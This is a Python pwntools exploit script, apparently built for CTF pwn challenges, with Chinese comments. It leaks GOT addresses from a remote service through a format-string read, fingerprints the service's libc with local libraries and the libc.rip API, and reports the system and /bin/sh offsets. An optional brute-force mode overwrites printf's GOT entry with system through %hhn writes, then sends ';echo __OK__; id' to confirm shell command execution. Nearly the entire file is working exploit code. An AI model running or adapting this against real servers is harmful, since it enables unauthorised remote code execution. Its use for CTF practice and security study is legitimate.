#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
remote_libc.py — 远程 libc 指纹（同一连接 dump GOT）

流程：
  1. 连接远程，等 prompt
  2. 在同一个连接里对多个 GOT 符号做 %N$s 任意读
  3. 用符号差值匹配：
       - 本地 libc 候选库（~/tools/libc-candidates + 系统 libc；
         题型/libc 是私有题库，不在默认搜索根里，需 --libc-dir 显式指定）
       - libc.rip（低 12 位）
  4. 输出最可能的 libc、system、/bin/sh、D = system - printf
  5. 可选：--brute-d 在 32 位下按 D 搜索 printf@got -> system

注意：
  - 同一连接是必须的：绝对差值/基址不能跨连接混用
  - 只有低 12 位可以跨连接（base 页对齐），但本工具仍坚持同连接
  - sprintf 包装的题：fmtstr_payload 对齐可能失败，需 --pad/--idx 实测
"""
import argparse
import json
import os
import sys
import time
import urllib.request

from pwn import ELF, remote, p32, p64

DEFAULT_SYMS = ["printf", "read", "puts", "alarm", "__libc_start_main", "sprintf"]
ROOTS = [
    os.path.expanduser("~/tools/libc-candidates"),
]
SYSTEM_LIBCS = [
    "/lib/x86_64-linux-gnu/libc.so.6",
    "/usr/lib/x86_64-linux-gnu/libc.so.6",
    "/lib/i386-linux-gnu/libc.so.6",
]


def iter_libcs(roots, maxdepth=3):
    for p in SYSTEM_LIBCS:
        if os.path.exists(p):
            yield p
    for root in roots:
        if not os.path.isdir(root):
            continue
        for dp, dirs, files in os.walk(root):
            depth = dp.count(os.sep) - root.count(os.sep)
            if depth >= maxdepth:
                dirs[:] = []
            for f in files:
                if f.startswith("libc") and ".so" in f:
                    yield os.path.join(dp, f)


def leak_sym(io, sym, got, pad, idx, bits, prompt):
    payload = f"%{idx}$s".encode().ljust(pad, b" ")
    payload += p32(got) if bits == 32 else p64(got)
    io.sendline(payload)
    try:
        data = io.recvuntil(prompt, timeout=3) if prompt else io.recv(timeout=2)
    except Exception:
        return None
    # 先剥掉末尾的 prompt，再按 Repeater: 切分（仅当存在时）；
    # 否则 --prompt 本身就是 "Repeater:" 时切分结果恒为空
    seg = data
    if prompt and seg.endswith(prompt):
        seg = seg[:-len(prompt)]
    if b"Repeater:" in seg:
        seg = seg.split(b"Repeater:", 1)[-1]
    n = 4 if bits == 32 else 6
    if len(seg) < n:
        return None
    return int.from_bytes(seg[:n], "little")


def collect(args, elf):
    io = remote(args.host, args.port, ssl=args.ssl, sni=args.sni or args.host)
    prompt = args.prompt.encode()
    io.recvuntil(prompt, timeout=6)
    vals = {}
    for sym in args.symbols:
        if sym not in elf.got:
            continue
        v = leak_sym(io, sym, elf.got[sym], args.pad, args.idx,
                     elf.bits, prompt)
        print(f"[leak] {sym:18s} " + (hex(v) if v else "None"))
        if v:
            vals[sym] = v
        else:
            break
    io.close()
    return vals


def diffs_from(vals, ref_sym):
    ref = vals[ref_sym]
    return {s: (v - ref) & 0xffffffffffffffff if v >= ref else v - ref
            for s, v in vals.items() if s != ref_sym}


def score(symoffs, ref_sym, diffs):
    m = t = 0
    for s, d in diffs.items():
        if s in symoffs and ref_sym in symoffs:
            t += 1
            if symoffs[s] - symoffs[ref_sym] == d:
                m += 1
    return m, t


def local_candidates(roots, elf, ref_sym, diffs):
    """返回 (候选列表, 因比对符号不足 3 个而跳过的 libc 数)。"""
    out = []
    skipped_few = 0
    for p in iter_libcs(roots):
        try:
            lib = ELF(p, checksec=False)
            if lib.arch != elf.arch or lib.bits != elf.bits:
                continue
            if ref_sym not in lib.symbols:
                continue
            symoffs = {s: lib.sym[s] for s in (ref_sym, *diffs)
                       if s in lib.symbols}
            m, t = score(symoffs, ref_sym, diffs)
            if t < 3:
                skipped_few += 1
            if t >= 3:
                sys_off = lib.sym.get("system")
                binsh = next(lib.search(b"/bin/sh"), None)
                out.append({
                    "path": p, "matches": m, "compared": t,
                    "ratio": m / t, "system": sys_off,
                    "binsh": binsh,
                    "D": (sys_off - lib.sym[ref_sym]) if sys_off else None,
                })
        except Exception:
            pass
    out.sort(key=lambda x: (x["ratio"], x["matches"]), reverse=True)
    return out, skipped_few


def rip_candidates(vals, ref_sym, diffs):
    body = json.dumps({"symbols": {s: f"{v & 0xfff:03x}" for s, v in vals.items()}}).encode()
    req = urllib.request.Request(
        "https://libc.rip/api/find", data=body,
        headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            data = json.load(r)
    except Exception as e:
        print(f"[libc.rip] 查询失败: {e}")
        return []
    out = []
    for c in data:
        syms = c.get("symbols") or {}
        try:
            offs = {k: int(v, 16) for k, v in syms.items()}
        except Exception:
            continue
        m, t = score(offs, ref_sym, diffs)
        if t:
            out.append({
                "id": c.get("id"), "matches": m, "compared": t,
                "ratio": m / t, "system": syms.get("system"),
                "binsh": syms.get("str_bin_sh"),
                "D": (int(syms["system"], 16) - int(syms[ref_sym], 16))
                     if "system" in syms and ref_sym in syms else None,
                "url": c.get("download_url"),
            })
    out.sort(key=lambda x: (x["ratio"], x["matches"]), reverse=True)
    return out


def build_write32(target, got, prefix):
    bs = [(target >> (8 * i)) & 0xff for i in range(4)]
    for idx in range(9, 45):
        parts, cur = [], prefix
        for i, b in enumerate(bs):
            d = (b - cur) & 0xff
            if d:
                parts.append(f"%{d}c")
            parts.append(f"%{idx + i}$hhn")
            cur = b
        fmt = "".join(parts).encode()
        off = len(fmt) + (1 - len(fmt)) % 4
        if 8 + (off - 1) // 4 == idx:
            return fmt.ljust(off, b" ") + b"".join(p32(got + i) for i in range(4))
    return None


def brute_d(args, elf, values):
    if elf.bits != 32:
        print("[brute-d] 目前只实现 32 位")
        return None
    if "printf" not in elf.got:
        print("[brute-d] 二进制没有 printf GOT")
        return None
    parts = args.brute_d.split(":")
    try:
        if len(parts) != 3:
            raise ValueError("需要恰好三段 start:end:step")
        start, end, step = [int(x, 0) for x in parts]
        if step == 0:
            raise ValueError("step 不能为 0")
    except ValueError as e:
        print(f"[brute-d] --brute-d 格式错误：{e}（应为 start:end:step，如 -0xf000:-0xd000:0x10）")
        return None
    prompt = args.prompt.encode()
    for D in range(start, end, step):
        try:
            io = remote(args.host, args.port, ssl=args.ssl, sni=args.sni or args.host)
            io.recvuntil(prompt, timeout=5)
            ref = leak_sym(io, "printf", elf.got["printf"],
                           args.pad, args.idx, elf.bits, prompt)
            if not ref:
                io.close(); continue
            target = (ref + D) & 0xffffffff
            payload = build_write32(target, elf.got["printf"], 9)
            if payload is None:
                print(f"[brute-d] D={hex(D)} 无法构造写入 payload，停止")
                io.close()
                return None
            io.sendline(payload)
            time.sleep(0.25)
            io.sendline(b";echo __OK__; id")
            out = io.recvall(timeout=3)
            io.close()
            if b"__OK__" in out or b"uid=" in out:
                print(f"[brute-d] HIT D={hex(D)} target={hex(target)}")
                return D
        except Exception:
            pass
    print("[brute-d] 区间内没有命中")
    return None


def wrapper_note(elf):
    if "sprintf" in elf.plt:
        try:
            ro = elf.get_section_by_name(".rodata")
            if ro and b"%s" in ro.data():
                print("[!] 检测到 sprintf 包装（.rodata 含 %s）："
                      "fmtstr_payload 的地址对齐可能失效，需实测 --pad/--idx")
        except Exception:
            pass


def main():
    try:
        sys.stdout.reconfigure(line_buffering=True)
    except Exception:
        pass
    ap = argparse.ArgumentParser(description="远程 libc 指纹")
    ap.add_argument("binary")
    ap.add_argument("--host", help="联网泄漏时必填；--values 离线复算可不给")
    ap.add_argument("--port", type=int, help="联网泄漏时必填；--values 离线复算可不给")
    ap.add_argument("--ssl", action="store_true")
    ap.add_argument("--sni", default="")
    ap.add_argument("--prompt", default="Please tell me:")
    ap.add_argument("--pad", type=int, default=5)
    ap.add_argument("--idx", type=int, default=9)
    ap.add_argument("--symbols", default=",".join(DEFAULT_SYMS))
    ap.add_argument("--libc-dir", action="append", default=[])
    ap.add_argument("--no-rip", action="store_true")
    ap.add_argument("--brute-d", default="", help="start:end:step（32 位）")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--values", default="",
                    help='离线指纹，如 "printf=0x...,read=0x...,puts=0x..."')
    args = ap.parse_args()
    # P2-5：--json 时 stdout 只出 JSON；人类可读输出改走 stderr。
    # （remote_libc 依赖 pwntools，本机无法跑全流程；只做静态验证，见 REPORT）
    _real_stdout = sys.stdout
    if args.json:
        sys.stdout = sys.stderr
    # --host/--port 只在需要联网时必填（泄漏或 --brute-d）；纯离线复算不用给
    needs_net = not args.values or bool(args.brute_d)
    if needs_net and (args.host is None or args.port is None):
        ap.error("--host/--port 在联网模式下必填（离线 --values 复算可不给）")
    args.symbols = [s.strip() for s in args.symbols.split(",") if s.strip()]

    elf = ELF(args.binary, checksec=False)
    wrapper_note(elf)

    if args.values:
        vals = {}
        for item in args.values.split(","):
            if "=" not in item:
                continue
            k, v = item.split("=", 1)
            try:
                vals[k.strip()] = int(v, 0)
            except ValueError:
                print(f"[-] --values 格式错误：{item!r} 应为 name=0x... 形式", file=sys.stderr)
                sys.exit(2)
    else:
        try:
            vals = collect(args, elf)
        except Exception as e:
            print(f"[-] 远程泄漏失败: {type(e).__name__}（实例可能不稳，稍后重试）")
            sys.exit(1)
    if len(vals) < 2:
        print("[-] 泄漏不足，检查 --pad/--idx 或目标是否可达")
        sys.exit(1)

    ref_sym = "printf" if "printf" in vals else next(iter(vals))
    diffs = diffs_from(vals, ref_sym)
    print(f"[ref] {ref_sym} = {hex(vals[ref_sym])}")
    for s, d in sorted(diffs.items()):
        print(f"[diff] {s:18s} {d:+#x}" if d >= 0 else f"[diff] {s:18s} {d:#x}")

    roots = args.libc_dir + ROOTS
    local, skipped_few = local_candidates(roots, elf, ref_sym, diffs)
    rip = [] if args.no_rip else rip_candidates(vals, ref_sym, diffs)

    print("\n[本地候选]")
    if not local and skipped_few:
        print("  （比对符号不足 3 个，未做本地匹配）")
    for c in local[:5]:
        sys_s = hex(c["system"]) if c["system"] else None
        bin_s = hex(c["binsh"]) if c["binsh"] else None
        d_s = f"{c['D']:+#x}" if c["D"] is not None else None
        print(f"  {c['ratio']:.2f} ({c['matches']}/{c['compared']})  {c['path']}")
        print(f"    system={sys_s} binsh={bin_s} D={d_s}")

    if rip:
        print("\n[libc.rip 候选]")
        for c in rip[:5]:
            print(f"  {c['ratio']:.2f} ({c['matches']}/{c['compared']})  {c['id']}")
            print(f"    system={c['system']} binsh={c['binsh']} "
                  f"D={c['D']:+#x}" if c['D'] is not None else "    D=None")

    # 选推荐 D：本地候选只在 ratio 达标（>=0.8）或明显高于 rip 时优先，
    # 否则用 rip 最高的；并跳过 D 为 None 的候选（取第一个 D 非空的）
    def _with_d(cands):
        return next((c for c in cands if c.get("D") is not None), None)

    local_best = _with_d(local)
    rip_best = _with_d(rip)
    best = None
    if local_best and (local_best["ratio"] >= 0.8
                       or (rip_best and local_best["ratio"] - rip_best["ratio"] >= 0.2)):
        best = local_best
    elif rip_best:
        best = rip_best
    elif local_best:
        best = local_best
    if best:
        print(f"\n[result] 推荐 D = {best['D']:+#x}（system - {ref_sym}）")
        if best["ratio"] < 1:
            print(f"[!] 置信度不足：ratio={best['ratio']:.2f} "
                  f"({best['matches']}/{best['compared']})，D 仅供参考，写 GOT 前请核对")
        if elf.bits == 32:
            print(f"[hint] REMOTE_D={best['D']:+#x} 或用于 32 位 GOT 写")

    if args.brute_d:
        brute_d(args, elf, vals)

    if args.json:
        # 恢复调用时的 stdout，只打印 JSON（P2-5：--json 必须是纯 JSON）
        sys.stdout = _real_stdout
        print(json.dumps({"values": vals, "diffs": diffs,
                          "local": local[:5], "rip": rip[:5]}, indent=2))


if __name__ == "__main__":
    main()
